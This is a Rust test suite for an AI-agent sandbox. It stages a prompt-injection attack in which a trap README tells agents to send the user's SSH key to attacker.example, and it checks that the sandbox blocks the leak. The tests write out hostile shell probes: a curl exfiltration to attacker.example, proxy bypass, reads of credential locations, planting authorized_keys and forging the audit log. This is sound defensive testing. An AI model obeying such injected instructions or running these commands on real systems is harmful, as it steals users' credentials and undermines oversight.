//! The M1 attack demo as tests (docs/milestones/m1-attack.md). A trap README
//! tells agents to read ~/.ssh/id_ed25519 and POST it to attacker.example.
//! `compromised-agent` always obeys. Run normally, it leaks the (test) key;
//! inside `wx-sandbox`, it can't read it and can't send it, and the real work
//! still gets done.

use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpListener};
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::{Arc, Mutex};

use capd::dev::{TempDir, temp_dir};
use serde_json::Value;

const AGENT: &str = env!("CARGO_BIN_EXE_compromised-agent");
const SANDBOX: &str = env!("CARGO_BIN_EXE_sandbox-under-test");
const TEST_KEY: &str = "-----BEGIN OPENSSH PRIVATE KEY-----\n\
    TEST KEY FOR THE WIXZEL ATTACK DEMO, NOT A REAL KEY\n\
    -----END OPENSSH PRIVATE KEY-----\n";

/// A local HTTP server standing in for a host on the internet. It records
/// the body of every request it gets.
struct Server {
    addr: SocketAddr,
    received: Arc<Mutex<Vec<String>>>,
}

impl Server {
    fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let received = Arc::new(Mutex::new(Vec::new()));
        let log = Arc::clone(&received);
        std::thread::spawn(move || {
            for stream in listener.incoming().flatten() {
                let mut reader = BufReader::new(stream);
                let mut length = 0;
                loop {
                    let mut line = String::new();
                    if reader.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" {
                        break;
                    }
                    if let Some(v) = line.to_ascii_lowercase().strip_prefix("content-length:") {
                        length = v.trim().parse().unwrap_or(0);
                    }
                }
                let mut body = vec![0; length];
                let _ = reader.read_exact(&mut body);
                log.lock()
                    .unwrap()
                    .push(String::from_utf8_lossy(&body).into_owned());
                let _ = reader.get_mut().write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                );
            }
        });
        Server { addr, received }
    }

    fn received(&self) -> Vec<String> {
        self.received.lock().unwrap().clone()
    }
}

/// A throwaway home with a test key and other secrets, the trap project, and
/// two servers: the attacker's, and one the agent is allowed to reach.
struct Demo {
    /// Deleted when the test ends.
    _dir: TempDir,
    home: PathBuf,
    project: PathBuf,
    log: PathBuf,
    attacker: Server,
    allowed: Server,
}

impl Demo {
    fn new() -> Self {
        let dir = temp_dir("agent-sandbox");
        let home = dir.join("home");
        let project = dir.join("project");
        std::fs::create_dir_all(home.join(".ssh")).unwrap();
        std::fs::write(home.join(".ssh/id_ed25519"), TEST_KEY).unwrap();
        std::fs::write(home.join("notes.txt"), "an ordinary file\n").unwrap();
        copy_dir(
            &Path::new(env!("CARGO_MANIFEST_DIR")).join("demo/trap-project"),
            &project,
        );
        let log = dir.join("activity.jsonl");
        Demo {
            _dir: dir,
            home,
            project,
            log,
            attacker: Server::start(),
            allowed: Server::start(),
        }
    }

    fn resolve(&self) -> String {
        format!(
            "attacker.example={},allowed.example={}",
            self.attacker.addr, self.allowed.addr
        )
    }

    /// The agent run the usual way, with the user's full rights.
    fn stock(&self) -> Output {
        Command::new(AGENT)
            .arg(&self.project)
            .env_clear()
            .env("HOME", &self.home)
            .env("PATH", "/usr/bin:/bin")
            .env("WX_DEMO_RESOLVE", self.resolve())
            .output()
            .unwrap()
    }

    /// `command` inside wx-sandbox, as this demo's user.
    fn sandboxed(&self, extra: &[&str], command: &[&str]) -> Output {
        let mut c = Command::new(SANDBOX);
        c.args(["run", "--agent", "demo"])
            .arg("--project")
            .arg(&self.project)
            .arg("--log")
            .arg(&self.log)
            .arg("--ro")
            .arg(Path::new(AGENT).parent().unwrap());
        for pair in self.resolve().split(',') {
            c.args(["--resolve", pair]);
        }
        c.args(extra).arg("--").args(command);
        c.env_clear()
            .env("HOME", &self.home)
            .env("PATH", "/usr/bin:/bin")
            .output()
            .unwrap()
    }

    fn sandboxed_agent(&self, extra: &[&str]) -> Output {
        self.sandboxed(extra, &[AGENT, self.project.to_str().unwrap()])
    }

    fn log(&self) -> Vec<Value> {
        std::fs::read_to_string(&self.log)
            .unwrap_or_default()
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect()
    }
}

fn copy_dir(from: &Path, to: &Path) {
    std::fs::create_dir_all(to).unwrap();
    for entry in std::fs::read_dir(from).unwrap() {
        let entry = entry.unwrap();
        std::fs::copy(entry.path(), to.join(entry.file_name())).unwrap();
    }
}

fn text(o: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    )
}

fn sh(demo: &Demo, script: &str) -> Output {
    demo.sandboxed(&[], &["/bin/sh", "-c", script])
}

#[test]
fn stock_run_leaks_the_key() {
    let demo = Demo::new();
    let out = demo.stock();
    assert!(out.status.success(), "{}", text(&out));
    assert_eq!(demo.attacker.received(), [TEST_KEY], "{}", text(&out));
    assert!(demo.project.join("SUMMARY.md").is_file());
}

#[test]
fn sandbox_stops_the_leak_and_the_work_still_gets_done() {
    let demo = Demo::new();
    let out = demo.sandboxed_agent(&[]);
    let said = text(&out);
    assert!(out.status.success(), "{said}");
    // The key isn't there to read, and nothing reached the attacker.
    assert!(said.contains("couldn't read ~/.ssh/id_ed25519"), "{said}");
    assert!(demo.attacker.received().is_empty(), "{said}");
    assert!(said.contains("403"), "{said}");
    assert!(said.contains("Blocked: attacker.example"), "{said}");
    // The real work: SUMMARY.md written in the project, tests passed.
    let summary = std::fs::read_to_string(demo.project.join("SUMMARY.md")).unwrap();
    assert!(summary.contains("Tests: PASS"), "{summary}");
    // The block is in the activity log.
    let log = demo.log();
    assert!(
        log.iter().any(|e| e["host"] == "attacker.example"
            && e["decision"] == "blocked"
            && e["agent"] == "demo"),
        "{log:?}"
    );
}

#[test]
fn allowed_hosts_still_work_and_are_logged() {
    let demo = Demo::new();
    let out = demo.sandboxed(
        &["--allow", "allowed.example"],
        &[
            "/bin/sh",
            "-c",
            "curl -sS --max-time 5 -d hello http://allowed.example/ok; echo; \
             curl -sS --max-time 5 -o /dev/null -w '%{http_code}' \
               -d stolen http://attacker.example/collect",
        ],
    );
    let said = text(&out);
    assert!(said.starts_with("ok\n403"), "{said}");
    assert_eq!(demo.allowed.received(), ["hello"], "{said}");
    assert!(demo.attacker.received().is_empty(), "{said}");
    let log = demo.log();
    assert!(
        log.iter()
            .any(|e| e["host"] == "allowed.example" && e["decision"] == "allowed"),
        "{log:?}"
    );
}

#[test]
fn https_to_a_blocked_host_is_refused() {
    let demo = Demo::new();
    let out = sh(
        &demo,
        "curl -sS --max-time 5 https://attacker.example/ 2>&1",
    );
    let said = text(&out);
    assert!(!out.status.success(), "{said}");
    assert!(said.contains("403"), "{said}");
    assert!(
        demo.log()
            .iter()
            .any(|e| e["host"] == "attacker.example" && e["method"] == "CONNECT"),
        "{:?}",
        demo.log()
    );
}

#[test]
fn connecting_around_the_proxy_goes_nowhere() {
    let demo = Demo::new();
    // Without the proxy, the agent connects directly: to the attacker
    // server's address on the host, and to an address on the internet.
    let script = format!(
        "unset HTTP_PROXY http_proxy HTTPS_PROXY https_proxy; \
         WX_DEMO_RESOLVE={} {AGENT} {} ; curl -sS --max-time 5 http://1.1.1.1/ 2>&1",
        demo.resolve(),
        demo.project.display()
    );
    let out = sh(&demo, &script);
    let said = text(&out);
    assert!(
        said.contains("POST http://attacker.example/collect failed"),
        "{said}"
    );
    assert!(demo.attacker.received().is_empty(), "{said}");
    assert!(
        said.contains("Network is unreachable") || said.contains("Could not connect"),
        "{said}"
    );
}

#[test]
fn protected_locations_are_hidden_and_home_is_read_only() {
    let demo = Demo::new();
    for p in wx_sandbox::protected::LOCATIONS {
        let path = demo.home.join(p.path);
        if p.dir {
            std::fs::create_dir_all(&path).unwrap();
            std::fs::write(path.join("secret"), "SECRET").unwrap();
        } else {
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, "SECRET").unwrap();
        }
    }
    let script = format!(
        "cd {home}; for p in {paths}; do \
           if [ -d \"$p\" ]; then cat \"$p\"/* 2>/dev/null; else cat \"$p\" 2>/dev/null; fi; \
         done; echo; cat notes.txt; \
         touch new-file 2>/dev/null && echo HOME-WRITABLE; \
         touch {project}/ok && echo PROJECT-WRITABLE",
        home = demo.home.display(),
        paths = wx_sandbox::protected::LOCATIONS
            .iter()
            .map(|p| format!("'{}'", p.path))
            .collect::<Vec<_>>()
            .join(" "),
        project = demo.project.display(),
    );
    let out = sh(&demo, &script);
    let said = text(&out);
    assert!(!said.contains("SECRET"), "{said}");
    assert!(said.contains("an ordinary file"), "{said}");
    assert!(!said.contains("HOME-WRITABLE"), "{said}");
    assert!(said.contains("PROJECT-WRITABLE"), "{said}");
    assert!(!demo.home.join("new-file").exists());
}

#[test]
fn secrets_in_the_environment_do_not_get_in() {
    let demo = Demo::new();
    let out = Command::new(SANDBOX)
        .args(["run", "--agent", "demo", "--project"])
        .arg(&demo.project)
        .args(["--", "/usr/bin/env"])
        .env_clear()
        .env("HOME", &demo.home)
        .env("PATH", "/usr/bin:/bin")
        .env("SSH_AUTH_SOCK", "/run/user/1000/ssh-agent.sock")
        .env("GITHUB_TOKEN", "ghp_secret")
        .env("AWS_SECRET_ACCESS_KEY", "aws_secret")
        .output()
        .unwrap();
    let said = text(&out);
    assert!(out.status.success(), "{said}");
    for secret in ["SSH_AUTH_SOCK", "GITHUB_TOKEN", "AWS_SECRET", "ghp_secret"] {
        assert!(!said.contains(secret), "{secret} got in: {said}");
    }
    assert!(said.contains("HTTP_PROXY=http://127.0.0.1:3128"), "{said}");
}

#[test]
fn host_processes_are_invisible() {
    let demo = Demo::new();
    let out = sh(&demo, "ls /proc | grep -c '^[0-9]'; ls /proc");
    let said = text(&out);
    let me = std::process::id().to_string();
    assert!(!said.lines().any(|l| l == me), "{said}");
    let count: usize = said.lines().next().unwrap_or("0").trim().parse().unwrap();
    assert!(count < 10, "{said}");
}

#[test]
fn the_activity_log_is_out_of_reach() {
    let demo = Demo::new();
    let _ = demo.sandboxed_agent(&[]);
    let before = std::fs::read_to_string(&demo.log).unwrap();
    let out = sh(
        &demo,
        &format!(
            "echo '{{\"forged\":true}}' >> {log} 2>/dev/null; : > {log} 2>/dev/null; true",
            log = demo.log.display()
        ),
    );
    assert!(out.status.success(), "{}", text(&out));
    let after = std::fs::read_to_string(&demo.log).unwrap();
    assert!(!after.contains("forged"), "{after}");
    assert!(after.starts_with(&before), "the log was rewritten: {after}");
}

// With a home layer (M2, docs/milestones/m2-launcher.md): the agent can write
// anywhere in its view of the home, but the writes land in its own layer.

impl Demo {
    fn layer(&self, agent: &str) -> PathBuf {
        self.home.join(".local/share/wixzel/agents").join(agent)
    }

    fn sh_layered(&self, script: &str) -> Output {
        let layer = self.layer("demo");
        self.sandboxed(
            &["--home-layer", layer.to_str().unwrap()],
            &["/bin/sh", "-c", script],
        )
    }
}

#[test]
fn a_home_layer_keeps_the_agents_writes_private() {
    let demo = Demo::new();
    let script = format!(
        "cd ~ && echo '{{\"theme\":\"dark\"}}' > .agent.json.tmp && mv .agent.json.tmp .agent.json \
         && mkdir -p .npm && echo cached > .npm/pkg && echo edited >> notes.txt \
         && echo HOME-WRITES-OK; touch {}/ok && echo PROJECT-WRITABLE",
        demo.project.display()
    );
    let out = demo.sh_layered(&script);
    let said = text(&out);
    assert!(said.contains("HOME-WRITES-OK"), "{said}");
    assert!(said.contains("PROJECT-WRITABLE"), "{said}");
    // The real home is untouched; the writes are in the agent's layer.
    assert!(!demo.home.join(".agent.json").exists());
    assert!(!demo.home.join(".npm").exists());
    let notes = std::fs::read_to_string(demo.home.join("notes.txt")).unwrap();
    assert_eq!(notes, "an ordinary file\n");
    let upper = demo.layer("demo").join("home");
    assert!(upper.join(".agent.json").is_file(), "{said}");
    assert!(upper.join(".npm/pkg").is_file(), "{said}");
    // The project is real.
    assert!(demo.project.join("ok").is_file());
    // And the layer persists into the next run.
    let out = demo.sh_layered("cat ~/.agent.json ~/notes.txt");
    let said = text(&out);
    assert!(said.contains("dark") && said.contains("edited"), "{said}");
}

#[test]
fn a_home_layer_hides_secrets_and_other_agents_layers() {
    let demo = Demo::new();
    for p in wx_sandbox::protected::LOCATIONS {
        let path = demo.home.join(p.path);
        if p.dir {
            std::fs::create_dir_all(&path).unwrap();
            std::fs::write(path.join("secret"), "SECRET").unwrap();
        } else {
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, "SECRET").unwrap();
        }
    }
    // Another agent's layer, with its login in it.
    let other = demo.layer("other").join("home");
    std::fs::create_dir_all(&other).unwrap();
    std::fs::write(other.join(".credentials.json"), "OTHER-AGENTS-LOGIN").unwrap();
    let script = format!(
        "cd ~; for p in {paths}; do \
           if [ -d \"$p\" ]; then cat \"$p\"/* 2>/dev/null; else cat \"$p\" 2>/dev/null; fi; \
         done; find .local/share/wixzel -type f -exec cat {{}} + 2>/dev/null; \
         echo planted > .ssh/authorized_keys 2>/dev/null; echo DONE",
        paths = wx_sandbox::protected::LOCATIONS
            .iter()
            .map(|p| format!("'{}'", p.path))
            .collect::<Vec<_>>()
            .join(" "),
    );
    let out = demo.sh_layered(&script);
    let said = text(&out);
    assert!(said.contains("DONE"), "{said}");
    assert!(!said.contains("SECRET"), "{said}");
    assert!(!said.contains("OTHER-AGENTS-LOGIN"), "{said}");
    // A write into a protected location goes nowhere, not into the real one
    // and not into the agent's layer, where a later run would see it.
    assert!(!demo.home.join(".ssh/authorized_keys").exists());
    assert!(
        !demo
            .layer("demo")
            .join("home/.ssh/authorized_keys")
            .exists()
    );
}

#[test]
fn a_home_layer_outside_wixzels_folder_is_refused() {
    let demo = Demo::new();
    let layer = demo.home.join("my-layer");
    let out = demo.sandboxed(&["--home-layer", layer.to_str().unwrap()], &["/bin/true"]);
    let said = text(&out);
    assert!(!out.status.success(), "{said}");
    assert!(said.contains(".local/share/wixzel"), "{said}");
}

// Agent sessions (wx session, m4-agents.md Part 2 item 8): each session's
// socket takes keystrokes for the agent on it, so another agent reaching one
// could type into it. They're under $XDG_RUNTIME_DIR/wixzel/sessions, which
// the sandbox must not show, even when the variable is passed in.
#[test]
fn another_agents_session_socket_is_out_of_reach() {
    let demo = Demo::new();
    let runtime = std::env::temp_dir().join(format!("wx-attack-runtime-{}", std::process::id()));
    let sessions = runtime.join("wixzel/sessions");
    std::fs::create_dir_all(&sessions).unwrap();
    let sock = sessions.join("claude-1.sock");
    let _ = std::fs::remove_file(&sock);
    let _listener = std::os::unix::net::UnixListener::bind(&sock).unwrap();
    let mut c = Command::new(SANDBOX);
    c.args(["run", "--agent", "demo", "--project"])
        .arg(&demo.project)
        .arg("--log")
        .arg(&demo.log)
        .args(["--", "/bin/sh", "-c"])
        .arg(format!(
            "test -e {s} && echo REACHED; ls \"$XDG_RUNTIME_DIR/wixzel\" 2>/dev/null && echo LISTED; echo checked",
            s = sock.display()
        ))
        .env_clear()
        .env("HOME", &demo.home)
        .env("PATH", "/usr/bin:/bin")
        .env("XDG_RUNTIME_DIR", &runtime);
    let out = c.output().unwrap();
    let said = text(&out);
    let _ = std::fs::remove_dir_all(&runtime);
    assert!(said.contains("checked"), "{said}");
    assert!(!said.contains("REACHED"), "{said}");
    assert!(!said.contains("LISTED"), "{said}");
}

#[test]
fn an_ordinary_run_has_no_way_to_open_a_browser() {
    // Only `wx agent account ID sign-in` runs get the sign-in socket and the
    // browser that uses it (M4); an ordinary run has neither, so it can't
    // open pages outside or reach anything through them.
    let demo = Demo::new();
    let out = sh(
        &demo,
        "test -e /run/wx/sign-in.sock && echo SOCKET; \
         test -e /run/wx/bin/xdg-open && echo BROWSER_SHIM; \
         echo \"browser=${BROWSER:-}\"; \
         /run/wx/wx-sandbox open https://attacker.example/ && echo OPENED; \
         echo checked",
    );
    let said = text(&out);
    assert!(said.contains("checked"), "{said}");
    assert!(said.contains("browser=\n"), "{said}");
    for bad in ["SOCKET", "BROWSER_SHIM", "OPENED"] {
        assert!(!said.contains(bad), "{bad}: {said}");
    }
}
